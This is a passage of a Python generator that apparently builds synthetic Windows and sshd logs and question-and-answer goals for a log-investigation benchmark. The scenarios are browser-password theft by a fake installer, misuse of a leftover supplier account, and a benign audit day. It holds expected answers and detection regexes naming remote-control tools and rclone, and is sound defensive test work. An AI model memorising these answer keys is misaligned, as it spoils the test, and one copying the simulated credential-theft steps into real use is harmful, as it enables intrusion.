        log.net(log.at(9, 18, sec), box, p, sink, 443)
    for (h, m, sec), mins in (((10, 37, 14), 32), ((11, 51, 26), 7)):
        log.session(log.at(h, m, sec), tickets, "hwinslade", stranger, mins, "password")
    port = log.port()
    log.sshd(log.at(10, 44, 2), media, f"Invalid user hwinslade from {stranger} port {port}")
    for sec in (9, 17, 26):
        log.sshd(log.at(10, 44, sec), media, f"Failed password for invalid user hwinslade from {stranger} port {port} ssh2")
    log.sshd(log.at(10, 44, 29), media, f"Connection closed by {stranger} port {port} [preauth]")

    rows = log.rows()
    entry = lines_where(rows, has(" lsp-tickets sshd", "Accepted", stranger))
    parts = {
        "install": Part(lines_where(rows, has("CuePointSetup.exe")), ["CuePointSetup.exe"]),
        "stores": Part(lines_where(rows, has("EventID=11 ", tmp + "\\")), ["Login Data", "logins.json", "key4.db"]),
        "sent": Part(lines_where(rows, has("EventID=3 ", sink)), [sink]),
        "entry": Part(entry, ["hwinslade"]),
        "refused": Part(lines_where(rows, has(" lsp-media sshd", "hwinslade")), ["lsp-media", "invalid user hwinslade"]),
        "stranger": Part(entry, [stranger]),
    }
    goals = [
        Goal("login-helper-g", "value", "cuepoint.exe keeps coming up at the box office and nobody there knows it. How did "
             "it get onto the PC?",
             r"PLAYHOUSE\hwinslade downloaded CuePointSetup.exe with Chrome on LSP-BOX2 at 09:12 and started it at 09:14; "
             "the setup program wrote cuepoint.exe to the user's AppData folder and started it.", ["install"],
             "cuepoint.exe"),
        Goal("login-visitor-g", "value", f"Our provider warned us about {stranger}. Whose name did it use on our servers, "
             "and where was it turned away?",
             "It signed in to lsp-tickets with hwinslade's password at 10:37 (until 11:09) and again at 11:51 (until "
             "11:58). On lsp-media the same name was refused at 10:44: that user does not exist there.",
             ["entry", "refused"],
             stranger),
        Goal("login-stores-g", "open", "Check whether any program helped itself to the passwords people keep in their "
             "browsers. I want the machine and the files.",
             "Yes: on LSP-BOX2 at 09:17 cuepoint.exe made copies of the Chrome and Edge Login Data files and of Firefox's "
             r"logins.json and key4.db in hwinslade's Temp\cp_7f1a folder.", ["stores"]),
        Goal("login-outbound-g", "open", "Was anything bundled up and shipped off to the internet from a PC this morning? "
             "Give me the destination.",
             f"cuepoint.exe on LSP-BOX2 wrote cp_7f1a.zip at 09:18 and then connected three times to {sink}:443.", ["sent"]),
        Goal("login-reuse-g", "cross", "Suppose logins were stolen from one of the PCs today: which PC was it, and did a "
             "stranger then turn up on a server with one of them?",
             "LSP-BOX2, hwinslade's PC, where cuepoint.exe copied the browsers' password files at 09:17. From 10:37 "
             f"{stranger}, an outside address, was logged in to lsp-tickets as hwinslade, who earlier came from LSP-BOX2.",
             ["stores", "stranger"]),
        Goal("login-feed-g", "none", "The sector mailing list says 203.0.113.171 is collecting theatre customers' data. Any "
             "contact with it from our side?",
             "None: 203.0.113.171 does not occur in the log.", value="203.0.113.171", absent=[r"203\.0\.113\.171"],
             about=["203.0.113.171"]),
    ]
    return Scenario("saved_logins", "A download at the box office (LSP-BOX2, hwinslade) brings cuepoint.exe, which copies "
                    "three browsers' password stores and sends them out; later an outside address logs in to lsp-tickets as "
                    "hwinslade and fails on lsp-media.", log.window, rows, parts, goals)


def test_account(seed: int = 7303) -> Scenario:
    site = Site("10.152.8.5", "10.152.8.9", "10.152.8.7", "10.152.8.15", "10.152.32.200",
                ("203.0.113.134", "203.0.113.141", "203.0.113.153", "203.0.113.160", "192.0.2.196", "192.0.2.201",
                 "192.0.2.207", "192.0.2.215", "192.0.2.231"))
    log = Day(seed, "2026-12-03", (10, 0), (14, 30), site)
    disp = Pc("HDW-DISP2", "10.152.32.52", r"HALDEN\nkaspar", "edge", PF + r"CourierDesk\courierdesk.exe",
              ("10.152.8.10", 8443),
              r"C:\ProgramData\CourierDesk\slip_{n}.pdf",
              ("Delivery round", "Collection list", "Return slip", "Packing list"))
    des = Pc("HDW-DES5", "10.152.32.55", r"HALDEN\sogundipe", "chrome", PF + r"CrownShape\crownshape.exe",
             ("10.152.8.12", 445),
             r"D:\Cases\case_{n}.crn", ("Case notes", "Shade photos", "Material sheet", "Implant guide"))
    adm = Pc("HDW-IT2", "10.152.32.62", r"HALDEN\rhofstra", "firefox",
             docs=("Asset register", "Wiring closet", "Toner stock", "Service contract"))
    mill = Pc("HDW-MILL1", "10.152.8.30")
    orders, scans, archive = (Host("hdw-orders", "10.152.8.10"), Host("hdw-scans", "10.152.8.12"),
                              Host("hdw-archive", "10.152.8.13"))
    left = r"HDW-MILL1\crownsoft-test"
    log.desk(disp, log.start, log.end, 100, ((log.at(12, 30), log.at(12, 58)),))
    log.desk(des, log.boot(des, log.at(10, 4)), log.end, 105, ((log.at(12, 45), log.at(13, 10)),))
    log.desk(adm, log.start, log.end, 115, ((log.at(12, 10), log.at(12, 30)),))

    # the queue service on the milling controller: one process until it is stopped, another from the restart on
    stop, again = log.at(12, 3, 44), log.at(12, 4, 31)
    queued = {k: Proc(r"C:\HaldenMill\millqueued.exe", (mill.name, "millqueued", k), SYSTEM) for k in ("old", "new")}

    def queue(act):
        return lambda t: None if stop <= t < again + timedelta(seconds=5) else act(t, queued["old" if t < stop else "new"])
    log.server(mill, 95, [
        queue(lambda t, p: log.make(t, mill, p, rf"D:\MillQueue\done\job_{log.rng.randrange(4000, 5000)}.log")),
        queue(lambda t, p: log.net(t, mill, p, orders.ip, 5432)), queue(lambda t, p: log.load(t, mill, p))])

    def delivery(t: datetime, src: Pc, client: Proc, user: str, files: list[tuple[float, str]]) -> None:
        """Files brought to the milling controller over SFTP: its own sshd and sftp-server show there."""
        log.net(t, src, client, mill.ip, 22)
        d = log.run(t + timedelta(seconds=0.4), mill, "sshd", parent="sshd", cmd="sshd.exe -R")
        p = log.run(t + timedelta(seconds=6), mill, "sftp-server", parent=d, user=user, cmd="sftp-server.exe")
        for after, name in files:
            log.make(t + timedelta(seconds=after), mill, p, rf"D:\MillQueue\{name}")
    cam = log.run(log.at(10, 19, 20), des, "winscp")
    for h, m in ((10, 20), (10, 53), (11, 34), (12, 12), (12, 39), (13, 21), (13, 58)):
        delivery(log.at(h, m) + log.secs(0, 50), des, cam, r"HDW-MILL1\camjobs",
                 [(8 + 5 * k, rf"jobs\job_{log.rng.randrange(4000, 5000)}.stl") for k in range(log.rng.randrange(1, 4))])

    log.jobs(orders, "labelfeed", "10.152.8.21", (10, 6), 35)
    log.jobs(scans, "scanpull", "10.152.8.21", (10, 12), 40)
    log.jobs(archive, "scanpull", "10.152.8.21", (10, 25), 50)
    log.session(log.at(10, 31, 15), archive, "rhofstra", adm, 16, "password", wrong=1)
    log.session(log.at(12, 57, 40), orders, "rhofstra", adm, 12)
    log.session(log.at(13, 33, 22), scans, "rhofstra", adm, 19)
    log.session(log.at(10, 44, 51), scans, "mdevlin", "10.152.33.71", 8, "password")
    log.session(log.at(12, 49, 10), archive, "ebramhall", "10.152.47.14", 22)
    log.session(log.at(13, 43, 36), orders, "kisaksen", "10.152.33.90", 5)
    log.once([
        ((10, 18), disp, PF + r"ScaleCheck\scalecheck.exe", "", "explorer"), ((10, 27), mill, "tzsync.exe", "", "svchost"),
        ((10, 36), des, PF + r"PenTablet\lenscal.exe", "/calibrate", "explorer"),
        ((10, 48), adm, "Taskmgr.exe", "/4", "explorer"),
        ((10, 57), mill, r"C:\HaldenMill\spindlelog.exe", "--daily", queued["old"]),
        ((11, 13), mill, "CompatTelRunner.exe", "", "svchost"),
        ((11, 29), des, PF + r"StlPeek\stlpeek.exe", r'"D:\Cases\bridge.stl"', cam),
        ((11, 37), adm, "dfrgui.exe", "", "explorer"),
        ((12, 22), des, "dccw.exe", "", "explorer"), ((12, 35), adm, "odbcad32.exe", "", "explorer"),
        ((13, 4), disp, "WFS.exe", "", "explorer"), ((13, 15), des, "fsquirt.exe", "", "explorer"),
        ((13, 19), adm, "nslookup.exe", "hdw-archive", "cmd"), ((13, 27), mill, "wermgr.exe", "-upload", "svchost"),
        ((13, 37), disp, "DpiScaling.exe", "", "explorer"),
        ((13, 49), des, PF + r"Google\Chrome\Application\chrome_proxy.exe", "--profile-directory=Default", "explorer"),
        ((14, 4), adm, "OptionalFeatures.exe", "", "explorer"), ((14, 11), disp, "ComputerDefaults.exe", "", "explorer"),
        ((14, 20), mill, PF + r"Windows Defender\MpCmdRun.exe", "SignatureUpdate", "defender")])

    # the left-over account, used from the dispatch PC
    log.run(log.at(11, 3, 12), disp, S32 + "notepad.exe", r'"\\HDW-FS\Common\Handover 2024\orders install notes.txt"')
    c = log.run(log.at(11, 7, 50), disp, "cmd")
    log.session(log.at(11, 8, 20), orders, "crownsoft-test", disp, 33, "password", wrong=2, parent=c)
    log.session(log.at(11, 17, 5), scans, "crownsoft-test", orders.ip, 9, "password")
    p = log.run(log.at(11, 46, 10), disp, "sftp", parent=c, cmd="sftp.exe crownsoft-test@hdw-mill1")
    delivery(log.at(11, 46, 10.5), disp, p, left, [(95, "rates_2027.csv"), (148, "shade_map.csv"), (371, "operators.ini")])
    p = log.run(log.at(12, 3, 2), disp, "ssh", parent=c, cmd="ssh.exe crownsoft-test@hdw-mill1")
    log.net(log.at(12, 3, 2.4), disp, p, mill.ip, 22)
    d = log.run(log.at(12, 3, 2.9), mill, "sshd", parent="sshd", cmd="sshd.exe -R")
    sh = log.run(log.at(12, 3, 9), mill, "cmd", parent=d, user=left, cmd="cmd.exe")
    for t, verb in ((stop, "stop"), (again - timedelta(seconds=1), "start")):
        log.run(t, mill, S32 + "sc.exe", parent=sh, user=left, cmd=f"sc.exe {verb} MillQueueSvc")
    log.run(again, mill, queued["new"], "--service", "services")

    rows = log.rows()
    into = lines_where(rows, has(" hdw-orders sshd", "Accepted", "crownsoft-test"))
    on_mill = has("Computer=HDW-MILL1 ", "User=" + left)
    parts = {
        "orders": Part(into, ["hdw-orders", disp.ip]),
        "scans": Part(lines_where(rows, has(" hdw-scans sshd", "Accepted", "crownsoft-test")), ["hdw-scans"]),
        "mill": Part(lines_where(rows, on_mill), ["HDW-MILL1"]),
        "replaced": Part(lines_where(rows, lambda r: on_mill(r) and "rates_2027.csv" in r),
                         ["crownsoft-test", "sftp-server.exe"]),
        "leftover": Part(lines_where(rows, has("sshd[", "Accepted", "crownsoft-test")), ["crownsoft-test"]),
        "restart": Part(lines_where(rows, has("MillQueueSvc")), ["MillQueueSvc"]),
        "desk": Part(lines_where(rows, lambda r: r"OpenSSH\ssh.exe" in r and "nkaspar" in r
                                 and ("@hdw-orders" in r or f"DestinationIp={orders.ip} " in r)), ["nkaspar", "HDW-DISP2"]),
    }
    goals = [
        Goal("test-trail-g", "value", "Draw up a list of the machines where crownsoft-test was active today, in the order "
             "it got to them.",
             "hdw-orders from 11:08 (from HDW-DISP2, 10.152.32.52, after two wrong passwords), hdw-scans from 11:17 (from "
             "hdw-orders), and HDW-MILL1 from 11:46 over SFTP and again at 12:03 with a shell.",
             ["orders", "scans", "mill"], "crownsoft-test"),
        Goal("test-rates-g", "value", "The prices in rates_2027.csv on the milling controller are wrong since lunch. Under "
             "which account was that file put there, and with what?",
             r"HDW-MILL1\crownsoft-test wrote D:\MillQueue\rates_2027.csv at 11:47 through an SFTP session "
             "(sftp-server.exe).",
             ["replaced"], "rates_2027.csv"),
        Goal("test-leftover-g", "open", "Are logins that a supplier or a project once left behind still being used on our "
             "Linux servers?",
             "Yes: crownsoft-test signed in with its password to hdw-orders at 11:08 and from there to hdw-scans at 11:17.",
             ["leftover"]),
        Goal("test-outage-g", "open", "Production lost a Windows service for a moment around noon. Find out which one was "
             "stopped and who was behind it.",
             r"MillQueueSvc on HDW-MILL1: HDW-MILL1\crownsoft-test ran sc.exe stop at 12:03:44 and sc.exe start at 12:04:30 "
             "in an SSH shell; millqueued.exe came back at 12:04:31.", ["restart"]),
        Goal("test-person-g", "cross", "Late this morning somebody who had no business there got into the order server. At "
             "whose desk was that person sitting, and which login did they type?",
             "At HDW-DISP2, the dispatch PC, in nkaspar's session: ssh.exe was started there at 11:08 and hdw-orders "
             "accepted the password of crownsoft-test from that PC's address. The log cannot show who was at the keyboard.",
             ["desk", "leftover"]),
        Goal("test-second-g", "none", "The supplier says their installers also had an account named crownsoft-admin. Has it "
             "been tried anywhere?",
             "No: crownsoft-admin does not occur in the log, neither as a login nor as a failed attempt.",
             value="crownsoft-admin", absent=[r"crownsoft[-_.]?adm"], about=["crownsoft-admin"]),
    ]
    return Scenario("test_account", "The supplier's left-over account crownsoft-test is used from the dispatch PC HDW-DISP2 "
                    "(nkaspar) on hdw-orders, from there on hdw-scans, and on HDW-MILL1, where tables are replaced and the "
                    "queue service is restarted.", log.window, rows, parts, goals)


def audit_day(seed: int = 7404) -> Scenario:
    site = Site("10.158.8.5", "10.158.8.9", "10.158.8.7", "10.158.8.40", "10.158.32.200",
                ("203.0.113.133", "203.0.113.138", "203.0.113.145", "203.0.113.155", "203.0.113.168", "192.0.2.197",
                 "192.0.2.205", "192.0.2.212", "192.0.2.228"))
    log = Day(seed, "2026-12-04", (8, 0), (12, 45), site)
    rent = PF + r"TenancyDesk\tenancydesk.exe"
    desk = Pc("TVH-DESK1", "10.158.32.21", r"TARNVALLEY\pnorrby", "edge", rent, ("10.158.8.40", 1433),
              r"C:\ProgramData\TenancyDesk\call_{n}.tmp", ("Call log", "Key handover", "Welcome letter", "Phone list"))
    rec = Pc("TVH-REC3", "10.158.32.33", r"TARNVALLEY\iwestcott", "chrome", rent, ("10.158.8.40", 1433),
             r"C:\ProgramData\TenancyDesk\file_{n}.tmp", ("Tenancy index", "Archive box", "Retention list", "Deed copy"))
    sec = Pc("TVH-SEC1", "10.158.32.61", r"TARNVALLEY\mhallard", "firefox",
             docs=("Audit schedule", "Control matrix", "Firewall rules", "Evidence list"))
    guests = [Pc(f"TVH-GUEST{k}", f"10.158.90.{20 + k}", rf"TVH-GUEST{k}\visitor{k}", b, guest=True,
                 docs=("Sample", "Working paper", "Question list")) for k, b in ((1, "chrome"), (2, "edge"))]
    srv = Pc("TVH-SRV2", "10.158.8.40")
    ledger, store = Host("tvh-ledger", "10.158.8.50"), Host("tvh-docstore", "10.158.8.52")
    for pc, (h, m), step, (bh, bm) in ((desk, (8, 2), 130, (12, 0)), (rec, (8, 14), 130, (11, 45)),
                                       (sec, (8, 6), 130, (10, 15)),
                                       (guests[0], (8, 44), 190, (10, 20)), (guests[1], (8, 51), 190, (10, 20))):
        log.desk(pc, log.boot(pc, log.at(h, m)), log.end, step, ((log.at(bh, bm), log.at(bh, bm + 14)),))
    log.server(srv, 150, [lambda t: log.make(t, srv, "system", "E:\\Shares\\" + log.rng.choice(
        ["Repairs\\job_", "Letters\\letter_", "Lettings\\viewing_"]) + f"{log.rng.randrange(1000, 9000)}.docx")])

    log.jobs(ledger, "rentfeed", "10.158.8.30", (8, 10), 30)
    log.jobs(store, "scanfiler", "10.158.8.30", (8, 22), 45)
    log.session(log.at(8, 37, 12), ledger, "mhallard", sec, 14)
    log.session(log.at(10, 52, 30), store, "mhallard", sec, 18, "password", wrong=1)
    log.session(log.at(9, 18, 44), store, "dpettifer", "10.158.33.14", 7, "password")
    log.session(log.at(11, 12, 9), ledger, "gsandhu", "10.158.47.8", 11)
    log.session(log.at(12, 26, 51), store, "wokafor", "10.158.33.27", 4)
    log.once([
        ((8, 27), srv, "cleanmgr.exe", "/autoclean /d C:", "svchost"),
        ((8, 49), desk, PF + r"StampDesk\stampdesk.exe", "", "explorer"),
        ((8, 57), sec, "gpresult.exe", r"/h C:\Evidence\gpresult.html", "cmd"),
        ((9, 2), guests[0], "control.exe", "/name Microsoft.Language", "explorer"),
        ((9, 9), guests[1], r"C:\Windows\ImmersiveControlPanel\SystemSettings.exe", "-ServerName:microsoft.windows",
         "svchost"),
        ((9, 13), rec, PF + r"BinderLabels\binderlabels.exe", "", "outlook"),
        ((9, 47), sec, "auditpol.exe", "/get /category:*", "cmd"),
        ((9, 58), rec, "WFS.exe", "", "explorer"), ((10, 6), desk, r"C:\Windows\HelpPane.exe", "-Embedding", "svchost"),
        ((10, 24), srv, r"C:\Windows\servicing\TrustedInstaller.exe", "", "services"),
        ((10, 38), sec, "manage-bde.exe", "-status", "cmd"),
        ((10, 51), guests[0], r"C:\Windows\splwow64.exe", "8192", "chrome"),
        ((11, 3), desk, "snippingtool.exe", "", "explorer"), ((11, 17), rec, "wiaacmgr.exe", "/SelectDevice", "explorer"),
        ((11, 38), guests[1], "fontview.exe", r'"C:\Users\visitor2\Downloads\Ledger Sans.ttf"', "edge"),
        ((11, 48), desk, "cttune.exe", "", "explorer"),
        ((12, 8), rec, r"C:\Program Files (x86)\Common Files\Adobe\ARM\1.0\AdobeARM.exe", "", "svchost"),
        ((12, 14), sec, "msinfo32.exe", "", "explorer"), ((12, 22), srv, "tzsync.exe", "", "svchost"),
        ((12, 33), desk, "eudcedit.exe", "", "explorer")])

    for pc, h, m in ((sec, 8, 55), (rec, 10, 11)):  # the command windows these two work from
        log.run(log.at(h, m, 22), pc, log.proc(pc, "cmd"))

    # the resets at the service desk, the copy for the auditors, their own PCs, the port check
    reset = ("kdrury", "lfairbank", "mchoudhury", "npetrov", "obrennan", "pwestlake", "rjankowski", "tasante")
    c = log.run(log.at(9, 25, 48), desk, "cmd")
    t = log.at(9, 26, 10)
    for name in reset:
        p = log.run(t, desk, S32 + "net.exe", parent=c, cmd=f"net.exe user {name} * /domain")
        log.net(t + log.secs(0.2, 0.6), desk, p, site.dns, 445)
        t += log.secs(45, 85)
    for k, year in enumerate((2024, 2025, 2026)):
        t = log.at(10, 12 + 8 * k, 5)
        p = log.run(t, rec, S32 + "Robocopy.exe", parent="cmd", cmd=rf"robocopy.exe D:\Tenancies\{year} "
                    rf"\\TVH-SRV2\Review\{year} /E")
        log.net(t + timedelta(seconds=0.5), rec, p, srv.ip, 445)
        for n in range(9):
            t += log.secs(20, 45)
            log.make(t, srv, "system", rf"E:\Shares\Review\{year}\tenancy_{year}{n * 37 + 104:04d}.pdf")
    lens = PF + r"AuditLens\auditlens.exe"
    for g, (h, m), to, mins in ((0, (9, 20), ledger, 48), (1, (9, 34), store, 41), (0, (10, 41), ledger, 35),
                                (1, (11, 6), store, 38), (1, (12, 3), ledger, 12)):
        t = log.at(h, m) + log.secs(0, 50)
        p = log.run(t, guests[g], lens, "--read-only")
        log.load(t + log.secs(0.2, 0.9), guests[g], p, "bcrypt")
        log.session(t + log.secs(5, 9), to, "audit-view", guests[g], mins, "password", client=p)
    t = log.at(11, 24, 6)
    p = log.run(t, sec, PF + r"PortWarden\portwarden.exe", parent="cmd",
                cmd="portwarden.exe --change CHG-2208 --note approved-for-audit --targets servers.txt")
    for target in (srv, ledger, store):
        for port in (22, 25, 80, 135, 139, 443, 445, 1433, 3306, 5432, 8080, 8443):
            t += log.secs(2, 8)
            n = log.net(t, sec, p, target.ip, port)
            if port == 22 and target is not srv:
                log.sshd(t + timedelta(seconds=1), target, f"Connection closed by {sec.ip} port {n} [preauth]")

    rows = log.rows()
    parts = {
        "check": Part(lines_where(rows, has(r"PortWarden\portwarden.exe")), ["portwarden.exe", "CHG-2208"]),
        "resets": Part(lines_where(rows, lambda r: "net.exe user " in r and "pnorrby" in r), list(reset)),
        "visitors": Part(lines_where(rows, has("EventID=3 ", "auditlens.exe")), ["TVH-GUEST", "auditlens.exe"]),
        "reading": Part(lines_where(rows, has("Accepted", "audit-view")), ["audit-view"]),
    }
    goals = [
        Goal("audit-knocking-g", "value", f"{sec.ip} tried a whole row of ports on our servers before noon. What was going "
             "on there, and had it been agreed?",
             "That is TVH-SEC1, where mhallard ran portwarden.exe at 11:24 under change CHG-2208, noted as approved for the "
             "audit: twelve ports each on TVH-SRV2, tvh-ledger and tvh-docstore. Harmless.", ["check"], sec.ip),
        Goal("audit-resets-g", "open", "I heard a string of passwords got changed in one go this morning. Which accounts "
             "were those, and who changed them?",
             r"TARNVALLEY\pnorrby, at the service desk PC TVH-DESK1, ran net.exe user for eight accounts from 09:26 to "
             "09:33: " + ", ".join(reset) + ".", ["resets"]),
        Goal("audit-visitors-g", "cross", "For the minutes of the audit: which of our servers did the visitors' computers "
             "sign in to, and what login were they given?",
             "TVH-GUEST1 signed in to tvh-ledger (09:20, 10:41) and TVH-GUEST2 to tvh-docstore (09:34, 11:06) and "
             "tvh-ledger (12:03), always as audit-view, with the program auditlens.exe.", ["visitors", "reading"]),
        Goal("audit-cloudcopy-g", "none", "With all those records being copied, I would like to rule out rclone.exe. Did it "
             "run on any desk or server?",
             "No: rclone.exe does not occur in the log.", value="rclone.exe", absent=["rclone"], about=["rclone"]),
        Goal("audit-remotehelp-g", "none", "Did anybody take over another person's screen today, with a remote support tool "
             "or Windows' own remote desktop?",
             "The log shows no such program and no connection to the ports they use.",
             absent=["teamviewer|anydesk|rustdesk|vnc|screenconnect|splashtop|logmein", "quickassist|msra|mstsc|rdpclip",
                     r"DestinationPort=(3389|59\d\d|6568|7070|21116)\b"], about=["remote", "screen"]),
        Goal("audit-outside-g", "none", "Have there been sign-ins to the Linux servers, successful or not, that came in "
             "from the internet rather than from our own network?",
             "No: every login, failed password and disconnect there comes from a 10.158 address.",
             absent=[r"sshd\[\d+\]: .*(from|by) (?!10\.158\.)\d"], about=["internet", "outside", "external", "public"]),
    ]
    return Scenario("audit_day", "Nothing bad: an announced port check from TVH-SEC1, eight password resets at the service "
                    "desk, a bulk copy of tenancy files to the review share, and two visitor PCs reading with audit-view.",
                    log.window, rows, parts, goals)


SCENARIOS = (web_form, saved_logins, test_account, audit_day)


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description=__doc__.split("\n\n")[0])
    ap.add_argument("--out", type=Path, default=Path("data/eval3"))
    args = ap.parse_args(argv)
    scenarios = [make() for make in SCENARIOS]
    if bad := problems(scenarios):
        print("\n".join(bad))
        return 1
    for sc in scenarios:
        write(args.out, sc)
        print(f"{sc.name}: {len(sc.rows)} lines, {len(sc.goals)} goals")
    return 0


if __name__ == "__main__":
    sys.exit(main())
